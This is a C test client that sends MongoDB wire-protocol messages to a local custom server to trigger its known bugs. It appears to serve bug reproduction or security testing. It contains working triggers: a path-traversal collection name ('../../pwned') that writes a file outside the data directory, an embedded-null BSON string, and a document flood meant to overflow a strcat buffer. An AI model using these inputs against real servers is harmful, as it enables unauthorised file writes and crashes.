#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/stat.h>
#include <bson/bson.h>

#define SERVER_IP "127.0.0.1"
#define SERVER_PORT 27017 // Default MongoDB port
#define MONGODB_HEADER_SIZE 16

/*
 * NOTE: For these tests to work, you must modify your server code to
 * connect the network handler (`mongodb_client_handler`) to the
 * database logic functions (`store_bson_document`, `find_documents`, etc.).
 * The client will send valid commands, but your server needs to be
 * temporarily updated to route them to the vulnerable code.
 */

// --- Helper Functions ---

/**
 * @brief Creates a TCP socket and connects to the server.
 * @return The socket file descriptor, or -1 on failure.
 */
int connect_to_server() {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        perror("Socket creation failed");
        return -1;
    }

    struct sockaddr_in serv_addr;
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(SERVER_PORT);

    if (inet_pton(AF_INET, SERVER_IP, &serv_addr.sin_addr) <= 0) {
        perror("Invalid address");
        close(sock);
        return -1;
    }

    if (connect(sock, (struct sockaddr *)&serv_addr, sizeof(serv_addr)) < 0) {
        printf("  [ERROR] Connection failed. Is the server running on port %d?\n", SERVER_PORT);
        close(sock);
        return -1;
    }
    printf("  [INFO] Connected to server at %s:%d\n", SERVER_IP, SERVER_PORT);
    return sock;
}

/**
 * @brief Wraps a BSON document in a MongoDB OP_MSG and sends it.
 */
void send_op_msg(int sock, bson_t *doc) {
    uint32_t doc_len = doc->len;
    // Total Length = Header + Flags + Kind Byte + BSON Document
    uint32_t total_len = MONGODB_HEADER_SIZE + 4 + 1 + doc_len;
    uint8_t *buffer = malloc(total_len);

    // Standard MongoDB Wire Protocol Header
    *(int32_t*)(buffer + 0) = total_len; // messageLength
    *(int32_t*)(buffer + 4) = 1234;      // requestID
    *(int32_t*)(buffer + 8) = 0;         // responseTo
    *(int32_t*)(buffer + 12) = 2013;     // opCode for OP_MSG

    // OP_MSG Body
    *(int32_t*)(buffer + 16) = 0; // flags
    buffer[20] = 0;              // Section Kind (0 for body)
    memcpy(buffer + 21, bson_get_data(doc), doc_len);

    printf("  [INFO] Sending %d bytes...\n", total_len);
    if (send(sock, buffer, total_len, 0) < 0) {
        perror("  [ERROR] Send failed");
    }

    free(buffer);
}

/**
 * @brief Helper to build and send a standard insert command.
 */
void create_and_send_insert(const char* collection, bson_t* doc_to_insert) {
    int sock = connect_to_server();
    if (sock < 0) return;

    bson_t *cmd = bson_new();
    bson_t docs_array;
    
    bson_append_utf8(cmd, "insert", -1, collection, -1);
    bson_append_array_begin(cmd, "documents", -1, &docs_array);
    bson_append_document(&docs_array, "0", -1, doc_to_insert);
    bson_append_array_end(cmd, &docs_array);

    send_op_msg(sock, cmd);

    bson_destroy(cmd);
    close(sock);
}


// --- Test Cases ---

/**
 * @brief Test 1: Sets up the file needed to trigger the heap corruption on load.
 */
void setup_load_crash_test() {
    printf("## 1. Testing Heap Corruption on Data Load ##\n");
    printf("  [SETUP] Creating './mongodb_data/users.json'...\n");

    mkdir("./mongodb_data", 0755); // Create directory, ignore error if it exists

    FILE *f = fopen("./mongodb_data/users.json", "w");
    if (!f) {
        perror("  [ERROR] Failed to create test file");
        return;
    }
    fprintf(f, "{\n  \"collection\": \"users\",\n  \"document_count\": 1,\n  \"documents\": [\n");
    fprintf(f, "    {\n      \"id\": \"1_12345678\",\n      \"data\": \"{\\\"name\\\":\\\"test\\\"}\",\n");
    fprintf(f, "      \"created\": 1672531200,\n      \"updated\": 1672531200\n    }\n  ]\n}\n");
    fclose(f);

    printf("  [ACTION] File created successfully.\n");
    printf("  [VERIFY] Now, stop this test program and run your server.\n");
    printf("  [EXPECTED] The server should crash immediately with a Segmentation Fault.\n\n");
}


/**
 * @brief Test 2: Sends BSON with a null byte to test data corruption on save.
 */
void test_data_corruption() {
    printf("## 2. Testing Data Corruption on BSON Save ##\n");
    printf("  [PRE-REQUISITE] Modify the server's 'mongodb_client_handler' to call\n");
    printf("                  'store_bson_document' when it receives an insert for the\n");
    printf("                  collection named 'corrupted_data'.\n");

    // BSON document: {"payload": "before_null\0after_null"}
    bson_t *doc = bson_new();
    const char *corrupted_string = "before_null\0after_null";
    // We must use a specific length to include the embedded null byte
    bson_append_utf8(doc, "payload", -1, corrupted_string, strlen("before_null") + 1 + strlen("after_null"));

    create_and_send_insert("corrupted_data", doc);

    printf("  [ACTION] Corrupted BSON data sent.\n");
    printf("  [VERIFY] Check the contents of './mongodb_data/corrupted_data.json'.\n");
    printf("  [EXPECTED] The 'data' field in the JSON will be truncated at the null byte.\n\n");

    bson_destroy(doc);
}

/**
 * @brief Test 3: Triggers the path traversal vulnerability.
 */
void test_path_traversal() {
    printf("## 3. Testing Path Traversal Vulnerability ##\n");
    printf("  [PRE-REQUISITE] Modify the server to handle insert requests and use the\n");
    printf("                  collection name from the client message.\n");

    bson_t *doc = bson_new();
    bson_append_utf8(doc, "status", -1, "pwned", -1);
    const char *malicious_collection = "../../pwned";

    printf("  [ACTION] Sending insert to malicious collection name: '%s'\n", malicious_collection);
    create_and_send_insert(malicious_collection, doc);

    printf("  [VERIFY] Check for a new file in the directory *above* your server's directory.\n");
    printf("  [EXPECTED] A file named 'pwned.json' now exists outside './mongodb_data'.\n\n");

    bson_destroy(doc);
}

/**
 * @brief Test 4: Triggers the find_documents buffer overflow.
 */
void test_find_overflow() {
     printf("## 4. Testing Buffer Overflow in find_documents ##\n");
     printf("  [PRE-REQUISITE] Modify the server to A) handle inserts and B) call 'find_documents'\n");
     printf("                  when it receives a 'find' command for 'large_collection'.\n");
     printf("  [INFO] Sending 30 documents to populate 'large_collection'...\n");

     for (int i = 0; i < 30; i++) {
        char key[16];
        sprintf(key, "doc_%d", i);
        bson_t *doc = bson_new();
        bson_append_utf8(doc, key, -1, "This is a moderately long string to fill up the buffer.", -1);
        create_and_send_insert("large_collection", doc);
        bson_destroy(doc);
        usleep(10000); // Small sleep to not overwhelm a simple server
     }

     printf("  [ACTION] Data population complete. Now sending a 'find' request.\n");
     int sock = connect_to_server();
     if (sock < 0) return;

     bson_t *find_cmd = bson_new();
     bson_append_utf8(find_cmd, "find", -1, "large_collection", -1);
     send_op_msg(sock, find_cmd);
     bson_destroy(find_cmd);
     close(sock);

     printf("  [VERIFY] The find command has been sent.\n");
     printf("  [EXPECTED] The server should crash due to a buffer overflow in `strcat`.\n");
     printf("             Run the server with ASan or Valgrind to confirm.\n\n");
}


int main() {
    printf("\n=======================================\n");
    printf("= MongoDB Server Bug Test Client      =\n");
    printf("=======================================\n\n");
    printf("This program will execute a series of tests against the custom MongoDB server.\n");
    printf("Please read the PRE-REQUISITE for each test.\n\n");


    setup_load_crash_test();

    // The following tests require a running server.
    test_data_corruption();

    test_path_traversal();
    
    test_find_overflow();
    printf("\nAll tests dispatched.\n");

    return 0;
}